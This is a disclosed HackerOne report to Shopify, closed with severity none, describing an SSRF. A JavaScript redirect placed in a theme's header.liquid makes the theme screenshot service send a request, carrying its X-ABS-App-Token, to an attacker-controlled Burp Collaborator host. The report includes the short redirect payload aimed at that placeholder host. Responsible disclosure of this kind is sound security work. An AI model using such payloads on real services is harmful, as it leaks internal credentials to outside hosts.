---
title: "Screenshot Service leaks X-ABS-App-Token"
type: raw-vuln-report
source: hackerone
program: shopify
platform_id: "1067443"
url: https://hackerone.com/reports/1067443
severity: none
state: closed
published: 2021-02-12
submitted: 2020-12-28
fetched_at: 2026-11-04
immutable: true
---

# Screenshot Service leaks X-ABS-App-Token

## Report Details
- **Report ID**: 1067443
- **URL**: https://hackerone.com/reports/1067443
- **State**: Closed
- **Severity**: none
- **Submitted**: 2020-12-28T13:13:15.641Z
- **Disclosed**: 2021-02-12T12:44:23.524Z

## Reporter
- **Username**: corraldev
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: shopify

## Vulnerability Information
1. Login and create a development store
2. Start Burp Suite and open a burp collaborator client then copy the collaborator payload
3. Edit the section header.liquid of your current theme. Adding this:

````
<script>
  window.location="https://[paste_here_collaborator]/";
</script>

````
Finally go to https://your-store.myshopify.com/admin/themes , in your collaborator client you should be able to read the server request

## Impact

This SSRF expose `X-ABS-App-Token: screenshot-service-production@████████` . 
Fortunately when you load another location than the preview page of your shop the screenshot isn't taken but can open the door to another vulnerabilities.

## Attachments
No attachments
